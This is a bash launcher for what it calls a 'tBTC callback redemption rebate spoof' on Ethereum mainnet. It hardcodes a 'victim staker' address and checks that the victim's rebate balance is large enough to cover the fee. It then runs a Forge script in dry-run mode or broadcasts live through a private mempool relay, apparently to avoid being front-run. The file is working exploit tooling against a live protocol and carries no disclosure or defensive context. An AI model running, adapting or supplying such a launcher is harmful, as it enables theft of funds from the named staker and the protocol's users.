#!/usr/bin/env bash
# EX-01 tBTC callback redemption rebate spoof - guarded launcher.
# Default = DRY-RUN (forge simulation, no broadcast).
# Broadcast requires --broadcast AND CONFIRM_BROADCAST=YES AND PRIVATE_RPC_URL (private mempool).
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; shift || true; elif [[ "${1:-}" == "--dry-run" ]]; then shift || true; fi
if [[ "$MODE" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES" ]] || { echo "ABORT: live broadcast requires CONFIRM_BROADCAST=YES" >&2; exit 2; }
  [[ -n "${PRIVATE_RPC_URL:-}" ]] || { echo "ABORT: live broadcast requires PRIVATE_RPC_URL (Flashbots Protect / MEV Blocker / bloXroute)" >&2; exit 2; }
fi
[[ -n "${PRIVATE_KEY:-}" ]] || { echo "ABORT: PRIVATE_KEY env var required (never commit it)" >&2; exit 2; }
[[ -n "${RPC_URL:-}" ]] || { echo "ABORT: RPC_URL env var required for read/simulation" >&2; exit 2; }
[[ -n "${REDEEMER_OUTPUT_SCRIPT:-}" ]] || { echo "ABORT: REDEEMER_OUTPUT_SCRIPT env var required (your fresh Bitcoin P2WPKH/P2PKH script, hex 0x...)" >&2; exit 2; }

CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "1" ]] || { echo "ABORT: RPC_URL chain id is $CHAIN_ID, expected 1 (Ethereum mainnet)" >&2; exit 2; }

REDEEM_SATS="${REDEEM_SATS:-1240000000}"
VICTIM_STAKER="${VICTIM_STAKER:-0x161537090510614dB39D451c84916E7A111464bc}"
export REDEEM_SATS VICTIM_STAKER

# Optional shell preflight: victim rebate cap must cover amount/500.
REQ_FEE=$(( REDEEM_SATS / 500 ))
AVAIL_HEX="$(cast call 0x0184739C32edc3471D3e4860c8E39a5f3Ff85A45 'getAvailableRebate(address)(uint64)' "$VICTIM_STAKER" --rpc-url "$RPC_URL")"
AVAIL="${AVAIL_HEX%% *}"
if (( AVAIL < REQ_FEE )); then
  echo "ABORT: victim $VICTIM_STAKER available rebate $AVAIL sat < required fee $REQ_FEE sat" >&2
  exit 2
fi
echo "Preflight: chain=1, victim=$VICTIM_STAKER availableRebate=$AVAIL sat, need=$REQ_FEE sat, redeemSats=$REDEEM_SATS"

if [[ "$MODE" == "broadcast" ]]; then
  PRIV_CHAIN="$(cast chain-id --rpc-url "$PRIVATE_RPC_URL")"
  [[ "$PRIV_CHAIN" == "1" ]] || { echo "ABORT: PRIVATE_RPC_URL chain id $PRIV_CHAIN != 1" >&2; exit 2; }
  echo "LIVE BROADCAST MODE: sending through configured private RPC via Forge script preflight; no keys printed."
  forge script BroadcastRedeem.s.sol --rpc-url "$PRIVATE_RPC_URL" --broadcast -vvvv
else
  echo "DRY-RUN MODE: simulating on RPC_URL; no transaction will be broadcast."
  forge script BroadcastRedeem.s.sol --rpc-url "$RPC_URL" -vvvv
fi
